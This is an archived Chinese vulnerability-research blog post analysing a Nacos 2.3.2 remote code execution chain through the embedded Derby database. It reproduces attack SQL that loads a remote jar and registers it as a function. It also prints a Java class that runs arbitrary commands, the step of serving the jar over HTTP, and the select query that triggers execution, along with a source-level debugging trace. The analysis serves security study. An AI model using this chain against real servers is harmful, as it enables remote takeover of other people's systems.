---
title: nacos-0day分析
author: N1ght
blog_name: N1ght
blog_url: https://www.n1ght.cn/
source_url: https://www.n1ght.cn/2024/08/20/nacos-0day%E5%88%86%E6%9E%90
published_at: '2024-08-20'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- java
- cve
summary: 首先下载pochttps://github.com/ayoundzw/nacos-poc 服务https://github.com/alibaba/nacos/releases/tag/2.3.2 开启调试修改 1set "NACOS_OPTS=%NACOS_OPTS%
  -agentlib:jdwp=transport...
license: 版权归原作者所有
content_hash: sha256:521f4d915ed986a08e6e97db0b1d48055d31654901083ba4f184b5e42a59f4d6
---

> **原文标题**：nacos-0day分析
> **作者 / 博客**：N1ght（[N1ght](https://www.n1ght.cn/)）
> **原文链接**：<https://www.n1ght.cn/2024/08/20/nacos-0day%E5%88%86%E6%9E%90>
> **发布日期**：2024-08-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 首先下载

### poc

<https://github.com/ayoundzw/nacos-poc>

### 服务

<https://github.com/alibaba/nacos/releases/tag/2.3.2>

## 开启调试

修改

```cmd
set "NACOS_OPTS=%NACOS_OPTS%  -agentlib:jdwp=transport=dt_socket,address=9000,server=y,suspend=n  -jar %BASE_DIR%\target\%SERVER%.jar"
```

看到poc

![](./images/01.webp)

查看sql语句
这个option_sql自始至终没有用到过

```python
post_sql = """CALL sqlj.install_jar('{service}', 'NACOS.{id}', 0)\n
        CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath','NACOS.{id}')\n
        CREATE FUNCTION S_EXAMPLE_{id}( PARAM VARCHAR(2000)) RETURNS VARCHAR(2000) PARAMETER STYLE JAVA NO SQL LANGUAGE JAVA EXTERNAL NAME 'test.poc.Example.exec'\n""".format(id=id,service=service);
        option_sql = "UPDATE ROLES SET ROLE='1' WHERE ROLE='1' AND ROLE=S_EXAMPLE_{id}('{cmd}')\n".format(id=id,cmd=command);
        get_sql = "select * from (select count(*) as b, S_EXAMPLE_{id}('{cmd}') as a from config_info) tmp /*ROWS FETCH NEXT*/".format(id=id,cmd=command);
```

首先

```sql
CALL sqlj.install_jar('{service}', 'NACOS.{id}', 0)
```

远程加载一个jar进来

```python
CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath','NACOS.{id}')
```

将这个类加入到derby.database.classpath

```sql
CREATE FUNCTION S_EXAMPLE_{id}( PARAM VARCHAR(2000)) RETURNS VARCHAR(2000) PARAMETER STYLE JAVA NO SQL LANGUAGE JAVA EXTERNAL NAME 'test.poc.Example.exec'
```

创建一个静态方法
返回值也要是String
poc就是

```java
package test.poc;

import java.io.InputStream;
import java.util.Scanner;

public class Example {
    public static String exec(String id)throws Exception{
        InputStream inputStream = Runtime.getRuntime().exec(id).getInputStream();
        String s = new Scanner(inputStream).next();
        return s;
    }

    public static void main(String[] args) {
        System.out.println("aaa");
    }
}
```

在idea里面打包一个类

![](./images/02.webp)

将生成的jar包重命名为download，然后python -m http.server 5000即可

## 调试

下载源码
搜索
/nacos/v1/cs/ops/data/removal
在com.alibaba.nacos.config.server.controller.ConfigOpsController#importDerby函数里面，有鉴权

```java
/**
 * // TODO the front page should appear operable The external data source is imported into derby.
 *
 * <p>mysqldump --defaults-file="XXX" --host=0.0.0.0 --protocol=tcp --user=XXX --extended-insert=FALSE \
 * --complete-insert=TRUE \ --skip-triggers --no-create-info --skip-column-statistics "{SCHEMA}" "{TABLE_NAME}" * * @param multipartFile {@link MultipartFile}
 * @return {@link DeferredResult}
 */@PostMapping(value = "/data/removal")
@Secured(action = ActionTypes.WRITE, resource = "nacos/admin")
public DeferredResult<RestResult<String>> importDerby(@RequestParam(value = "file") MultipartFile multipartFile) {
    DeferredResult<RestResult<String>> response = new DeferredResult<>();
    if (!DatasourceConfiguration.isEmbeddedStorage()) {
        response.setResult(RestResultUtils.failed("Limited to embedded storage mode"));
        return response;
    }
    DatabaseOperate databaseOperate = ApplicationUtils.getBean(DatabaseOperate.class);
    WebUtils.onFileUpload(multipartFile, file -> {
        NotifyCenter.publishEvent(new DerbyImportEvent(false));
        databaseOperate.dataImport(file).whenComplete((result, ex) -> {
            NotifyCenter.publishEvent(new DerbyImportEvent(true));
            if (Objects.nonNull(ex)) {
                response.setResult(RestResultUtils.failed(ex.getMessage()));
                return;
            }
            response.setResult(result);
        });
    }, response);
    return response;
}
```

![](./images/03.webp)

发现文件上传，有个临时文件看看内容是什么

![](./images/04.webp)

内容是导入恶意jar包的sql代码

![](./images/05.webp)

发现在数据导入的时候

![](./images/06.webp)

通过一行行设置sql代码进入List集合

![](./images/07.webp)

再次进入doDataImport

![](./images/08.webp)

进入batchUpdate

![](./images/09.webp)

![](./images/10.webp)

调用了execute

![](./images/11.webp)

调用了BatchUpdateStatementCallback#doInStatement函数
最后调用stmt.executeBatch函数执行数据库操作命令

![](./images/12.webp)

这样恶意jar就已经加载进入数据库了
再次使用select查询数据库就能执行恶意命令，p牛师傅给出过一个链接
<https://github.com/alibaba/nacos/issues/4463>

![](./images/13.webp)

存在任意sql执行

```sql
get_sql = "select * from (select count(*) as b, S_EXAMPLE_{id}('{cmd}') as a from config_info) tmp /*ROWS FETCH NEXT*/".format(id=id,cmd=command);
```

所以即可执行命令
现在有鉴权

```java
@GetMapping(value = "/derby")
@Secured(action = ActionTypes.READ, resource = "nacos/admin")
public RestResult<Object> derbyOps(@RequestParam(value = "sql") String sql) {
    String selectSign = "SELECT";
    String limitSign = "ROWS FETCH NEXT";
    String limit = " OFFSET 0 ROWS FETCH NEXT 1000 ROWS ONLY";
    try {
        if (!DatasourceConfiguration.isEmbeddedStorage()) {
            return RestResultUtils.failed("The current storage mode is not Derby");
        }
        LocalDataSourceServiceImpl dataSourceService = (LocalDataSourceServiceImpl) DynamicDataSource
                .getInstance().getDataSource();
        if (StringUtils.startsWithIgnoreCase(sql, selectSign)) {
            if (!StringUtils.containsIgnoreCase(sql, limitSign)) {
                sql += limit;
            }
            JdbcTemplate template = dataSourceService.getJdbcTemplate();
            List<Map<String, Object>> result = template.queryForList(sql);
            return RestResultUtils.success(result);
        }
        return RestResultUtils.failed("Only query statements are allowed to be executed");
    } catch (Exception e) {
        return RestResultUtils.failed(e.getMessage());
    }
}
```
